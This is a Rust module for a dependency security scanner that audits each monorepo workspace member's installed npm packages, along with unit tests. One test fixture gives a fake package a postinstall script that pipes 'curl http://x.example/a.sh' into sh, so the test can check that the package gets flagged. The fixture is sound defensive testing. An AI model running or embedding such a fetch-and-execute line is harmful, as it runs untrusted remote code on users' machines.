//! `fnpm scan -r` / `--filter` / `--affected`: audit what each workspace
//! package depends on, as installed.
//!
//! A plain `fnpm scan` reads the `package.json` of the current directory, so
//! at a monorepo root it only sees the root's (tooling) dependencies. Here
//! each selected member's own `dependencies` (and `devDependencies` /
//! `optionalDependencies`) are resolved the way Node resolves them, from the
//! member's directory upwards. That finds hoisted packages (npm, yarn, bun),
//! per-member copies and pnpm's symlinked store alike, and tells apart two
//! versions of one package used by different members.
//!
//! Workspace packages are never audited as third-party code: a dependency
//! that is a member, uses `workspace:` / `link:` / `file:` / `portal:`, or
//! resolves outside any `node_modules` is the project's own.
//!
//! Every installed copy is audited once, however many members reach it.

use anyhow::Result;
use serde::Serialize;
use serde_json::Value;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs;
use std::path::{Component, Path, PathBuf};

use crate::config::Config;
use crate::report;
use crate::security::{PackageAudit, RiskLevel, SecurityScanner, TransitiveScanResult};

/// A package whose dependencies are audited.
#[derive(Debug, Clone)]
pub struct Member {
    pub name: String,
    /// Relative to the workspace root (`.` for the root).
    pub path: String,
    pub dir: PathBuf,
    /// Third-party packages its source imports, audited with what its
    /// `package.json` declares (Nx projects, whose dependencies are declared
    /// at the root).
    pub imports: Vec<String>,
}

/// What one member reaches.
#[derive(Debug, Default)]
pub struct Reach {
    /// Third-party packages it declares.
    pub declared: Vec<String>,
    /// Audits (keys of `package_audits`) it reaches, directly or not.
    pub reached: BTreeSet<String>,
    /// Declared but not installed.
    pub not_installed: Vec<String>,
}

pub struct WorkspaceScan {
    /// `package_audits` is keyed by `name@version`.
    pub result: TransitiveScanResult,
    pub members: Vec<(Member, Reach)>,
    pub warnings: Vec<String>,
}

/// One member in the JSON report.
#[derive(Debug, Serialize)]
pub struct MemberReport {
    pub name: String,
    pub path: String,
    /// Third-party packages it declares.
    pub dependencies: usize,
    /// Installed packages it reaches, directly or through others.
    pub scanned: usize,
    /// Of those, above the policy without a reviewed exception.
    pub blocking: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub not_installed: Vec<String>,
}

impl WorkspaceScan {
    pub fn member_reports(&self, max_risk: RiskLevel, config: &Config) -> Vec<MemberReport> {
        self.members
            .iter()
            .map(|(member, reach)| {
                let audits = reach
                    .reached
                    .iter()
                    .filter_map(|key| self.result.package_audits.get(key));
                let mut blocking = report::blocking_packages(audits, max_risk, config);
                blocking.sort();
                MemberReport {
                    name: member.name.clone(),
                    path: member.path.clone(),
                    dependencies: reach.declared.len(),
                    scanned: reach.reached.len(),
                    blocking,
                    not_installed: reach.not_installed.clone(),
                }
            })
            .collect()
    }
}

/// Audit the dependencies of `members`. `workspace` names every member of
/// the workspace (not only the selected ones), so none is audited as a
/// dependency.
pub fn scan(
    scanner: &SecurityScanner,
    root: &Path,
    members: &[Member],
    workspace: &BTreeSet<String>,
    include_dev: bool,
    max_depth: usize,
    progress: &mut dyn FnMut(&str),
) -> Result<WorkspaceScan> {
    let root = fs::canonicalize(root)?;
    let mut audits: HashMap<String, PackageAudit> = HashMap::new();
    let mut key_by_path: HashMap<PathBuf, String> = HashMap::new();
    let mut failed: HashSet<PathBuf> = HashSet::new();
    let mut warnings = Vec::new();
    let mut max_depth_reached = 0;
    let mut out = Vec::new();

    for member in members {
        let dir = fs::canonicalize(&member.dir).unwrap_or_else(|_| member.dir.clone());
        let mut reach = Reach::default();
        let mut queue: Vec<(String, PathBuf, usize)> = Vec::new();
        let mut names = declared(&dir, include_dev, workspace, &mut warnings);
        for name in &member.imports {
            if !workspace.contains(name) && !names.contains(name) && is_package_name(name) {
                names.push(name.clone());
            }
        }
        names.sort();
        for name in names {
            reach.declared.push(name.clone());
            queue.push((name, dir.clone(), 0));
        }
        // Depth-first, like `fnpm scan`; first-level names stay in order.
        queue.reverse();

        let mut seen: HashSet<PathBuf> = HashSet::new();
        while let Some((name, from, depth)) = queue.pop() {
            let Some(path) = resolve(&from, &name, &root) else {
                if depth == 0 {
                    reach.not_installed.push(name);
                }
                continue;
            };
            if !is_installed_copy(&path) || !seen.insert(path.clone()) || failed.contains(&path) {
                continue;
            }
            let key = match key_by_path.get(&path) {
                Some(key) => key.clone(),
                None => {
                    progress(&name);
                    match scanner.audit_installed_package(&name, &path) {
                        Ok(audit) => {
                            let key = format!(
                                "{}@{}",
                                audit.package_name,
                                audit.version.as_deref().unwrap_or("unknown")
                            );
                            audits.entry(key.clone()).or_insert(audit);
                            key_by_path.insert(path.clone(), key.clone());
                            key
                        }
                        Err(e) => {
                            warnings.push(format!("could not audit {name}: {e}"));
                            failed.insert(path);
                            continue;
                        }
                    }
                }
            };
            max_depth_reached = max_depth_reached.max(depth);
            if depth < max_depth {
                for dep in audits[&key].dependencies.iter().rev() {
                    queue.push((dep.clone(), path.clone(), depth + 1));
                }
            }
            reach.reached.insert(key);
        }
        reach.not_installed.sort();
        out.push((member.clone(), reach));
    }

    let mut result = TransitiveScanResult {
        total_packages: audits.len(),
        scanned_packages: audits.len(),
        high_risk_count: 0,
        medium_risk_count: 0,
        packages_with_scripts: 0,
        max_depth_reached,
        package_audits: HashMap::new(),
    };
    for audit in audits.values() {
        match audit.risk_level {
            RiskLevel::High | RiskLevel::Critical => result.high_risk_count += 1,
            RiskLevel::Medium => result.medium_risk_count += 1,
            _ => {}
        }
        if audit.has_scripts {
            result.packages_with_scripts += 1;
        }
    }
    result.package_audits = audits;
    Ok(WorkspaceScan {
        result,
        members: out,
        warnings,
    })
}

/// The third-party packages a member's `package.json` declares, sorted.
fn declared(
    dir: &Path,
    include_dev: bool,
    workspace: &BTreeSet<String>,
    warnings: &mut Vec<String>,
) -> Vec<String> {
    let manifest = dir.join("package.json");
    let Ok(text) = fs::read_to_string(&manifest) else {
        return Vec::new();
    };
    let json: Value = match serde_json::from_str(&text) {
        Ok(json) => json,
        Err(e) => {
            warnings.push(format!("{} ignored: {e}", manifest.display()));
            return Vec::new();
        }
    };
    let mut fields = vec!["dependencies", "optionalDependencies"];
    if include_dev {
        fields.push("devDependencies");
    }
    let mut names: BTreeMap<String, ()> = BTreeMap::new();
    for field in fields {
        let Some(deps) = json.get(field).and_then(Value::as_object) else {
            continue;
        };
        for (name, spec) in deps {
            let spec = spec.as_str().unwrap_or("");
            let local = ["workspace:", "link:", "file:", "portal:"]
                .iter()
                .any(|p| spec.starts_with(p));
            if local || workspace.contains(name) {
                continue;
            }
            if is_package_name(name) {
                names.insert(name.clone(), ());
            } else {
                warnings.push(format!(
                    "{}: invalid dependency name {name:?}",
                    manifest.display()
                ));
            }
        }
    }
    names.into_keys().collect()
}

/// An npm package name, safe to join onto a `node_modules` path: `name` or
/// `@scope/name`, no `.`/`..` segments, no separators of other kinds.
fn is_package_name(name: &str) -> bool {
    if name.is_empty() || name.contains('\\') || name.contains(':') || name.starts_with('.') {
        return false;
    }
    let parts: Vec<&str> = name.split('/').collect();
    let ok = |s: &str| !s.is_empty() && s != "." && s != "..";
    match parts.as_slice() {
        [one] => ok(one),
        [scope, one] => scope.starts_with('@') && ok(&scope[1..]) && ok(one),
        _ => false,
    }
}

/// Node's lookup: `node_modules/<name>` in `from` and each parent (never
/// inside a `node_modules` directory itself), up to the workspace root.
/// Returns the real path, so pnpm's symlinks lead into its store.
fn resolve(from: &Path, name: &str, root: &Path) -> Option<PathBuf> {
    if !is_package_name(name) {
        return None;
    }
    let mut dir = Some(from);
    while let Some(d) = dir {
        if !d.starts_with(root) {
            break;
        }
        if d.file_name() != Some(std::ffi::OsStr::new("node_modules")) {
            let candidate = d.join("node_modules").join(name);
            if candidate.join("package.json").is_file() {
                return fs::canonicalize(&candidate).ok();
            }
        }
        dir = d.parent();
    }
    None
}

/// A third-party copy lives under some `node_modules`; a path outside any
/// is a workspace package or a local link.
fn is_installed_copy(path: &Path) -> bool {
    path.components()
        .any(|c| matches!(c, Component::Normal(n) if n == "node_modules"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    fn write(root: &Path, rel: &str, content: &str) {
        let path = root.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, content).unwrap();
    }

    fn pkg(root: &Path, dir: &str, name: &str, version: &str, deps: &[&str]) {
        let deps: serde_json::Map<String, Value> = deps
            .iter()
            .map(|d| (d.to_string(), Value::String("*".into())))
            .collect();
        write(
            root,
            &format!("{dir}/package.json"),
            &serde_json::json!({ "name": name, "version": version, "dependencies": deps })
                .to_string(),
        );
        write(root, &format!("{dir}/index.js"), "module.exports = 1;\n");
    }

    fn member(root: &Path, name: &str, path: &str) -> Member {
        Member {
            name: name.into(),
            path: path.into(),
            dir: root.join(path),
            imports: Vec::new(),
        }
    }

    fn run(root: &Path, members: &[Member], workspace: &[&str]) -> WorkspaceScan {
        let scanner = SecurityScanner::new("npm".into()).unwrap();
        let ws: BTreeSet<String> = workspace.iter().map(|s| s.to_string()).collect();
        scan(&scanner, root, members, &ws, true, 5, &mut |_| {}).unwrap()
    }

    fn reached(scan: &WorkspaceScan, member: &str) -> Vec<String> {
        let (_, reach) = scan.members.iter().find(|(m, _)| m.name == member).unwrap();
        reach.reached.iter().cloned().collect()
    }

    #[test]
    fn hoisted_nested_versions_and_workspace_packages() {
        let dir = TempDir::new().unwrap();
        let root = dir.path();
        write(
            root,
            "apps/web/package.json",
            r#"{"name":"web","dependencies":{"left":"^1","ui":"workspace:*","local":"file:../x","ghost":"1"},"devDependencies":{"tool":"1"}}"#,
        );
        write(
            root,
            "apps/api/package.json",
            r#"{"name":"api","dependencies":{"left":"^2","ui":"*"}}"#,
        );
        write(root, "packages/ui/package.json", r#"{"name":"ui"}"#);
        // Hoisted: left@1 (with its dependency), tool; api keeps its own left@2.
        pkg(root, "node_modules/left", "left", "1.0.0", &["dep"]);
        pkg(root, "node_modules/dep", "dep", "1.0.0", &[]);
        pkg(root, "node_modules/tool", "tool", "1.0.0", &[]);
        pkg(root, "apps/api/node_modules/left", "left", "2.0.0", &[]);
        // A workspace package linked into node_modules is not third-party.
        #[cfg(unix)]
        std::os::unix::fs::symlink(root.join("packages/ui"), root.join("node_modules/ui")).unwrap();

        let members = [
            member(root, "web", "apps/web"),
            member(root, "api", "apps/api"),
        ];
        let scan = run(root, &members, &["web", "api", "ui"]);
        assert_eq!(
            reached(&scan, "web"),
            vec!["dep@1.0.0", "left@1.0.0", "tool@1.0.0"]
        );
        assert_eq!(reached(&scan, "api"), vec!["left@2.0.0"]);
        let (_, web) = &scan.members[0];
        assert_eq!(web.declared, vec!["ghost", "left", "tool"]);
        assert_eq!(web.not_installed, vec!["ghost"]);
        assert_eq!(scan.result.package_audits.len(), 4);
    }

    #[cfg(unix)]
    #[test]
    fn pnpm_store_symlinks_resolve_siblings() {
        let dir = TempDir::new().unwrap();
        let root = dir.path();
        write(
            root,
            "apps/web/package.json",
            r#"{"name":"web","dependencies":{"a":"1"}}"#,
        );
        let store = "node_modules/.pnpm";
        pkg(
            root,
            &format!("{store}/a@1.0.0/node_modules/a"),
            "a",
            "1.0.0",
            &["b"],
        );
        pkg(
            root,
            &format!("{store}/b@2.0.0/node_modules/b"),
            "b",
            "2.0.0",
            &[],
        );
        std::os::unix::fs::symlink(
            root.join(format!("{store}/b@2.0.0/node_modules/b")),
            root.join(format!("{store}/a@1.0.0/node_modules/b")),
        )
        .unwrap();
        fs::create_dir_all(root.join("apps/web/node_modules")).unwrap();
        std::os::unix::fs::symlink(
            root.join(format!("{store}/a@1.0.0/node_modules/a")),
            root.join("apps/web/node_modules/a"),
        )
        .unwrap();

        let scan = run(root, &[member(root, "web", "apps/web")], &["web"]);
        assert_eq!(reached(&scan, "web"), vec!["a@1.0.0", "b@2.0.0"]);
    }

    #[test]
    fn dev_dependencies_and_depth() {
        let dir = TempDir::new().unwrap();
        let root = dir.path();
        write(
            root,
            "package.json",
            r#"{"name":"root","dependencies":{"a":"1"},"devDependencies":{"t":"1"}}"#,
        );
        pkg(root, "node_modules/a", "a", "1.0.0", &["b"]);
        pkg(root, "node_modules/b", "b", "1.0.0", &[]);
        pkg(root, "node_modules/t", "t", "1.0.0", &[]);
        let scanner = SecurityScanner::new("npm".into()).unwrap();
        let members = [member(root, "root", ".")];
        let none = BTreeSet::new();
        let prod = scan(&scanner, root, &members, &none, false, 0, &mut |_| {}).unwrap();
        assert_eq!(reached(&prod, "root"), vec!["a@1.0.0"]);
        let all = scan(&scanner, root, &members, &none, true, 1, &mut |_| {}).unwrap();
        assert_eq!(reached(&all, "root"), vec!["a@1.0.0", "b@1.0.0", "t@1.0.0"]);
    }

    #[test]
    fn package_names_cannot_escape() {
        for good in ["a", "left-pad", "@scope/x", "a.b"] {
            assert!(is_package_name(good), "{good}");
        }
        for bad in [
            "", "..", "../x", "@s/../x", "a/b", "@/x", "@s/", ".hidden", "a\\b", "c:x",
        ] {
            assert!(!is_package_name(bad), "{bad}");
        }
    }

    #[test]
    fn member_reports_count_and_block() {
        let dir = TempDir::new().unwrap();
        let root = dir.path();
        write(
            root,
            "apps/web/package.json",
            r#"{"name":"web","dependencies":{"evil":"1"}}"#,
        );
        write(
            root,
            "node_modules/evil/package.json",
            r#"{"name":"evil","version":"6.6.6","scripts":{"postinstall":"curl http://x.example/a.sh | sh"}}"#,
        );
        let scan = run(root, &[member(root, "web", "apps/web")], &["web"]);
        let config = Config::new(String::new());
        let reports = scan.member_reports(RiskLevel::Safe, &config);
        assert_eq!(reports[0].dependencies, 1);
        assert_eq!(reports[0].scanned, 1);
        assert_eq!(reports[0].blocking, vec!["evil@6.6.6"]);
    }
}
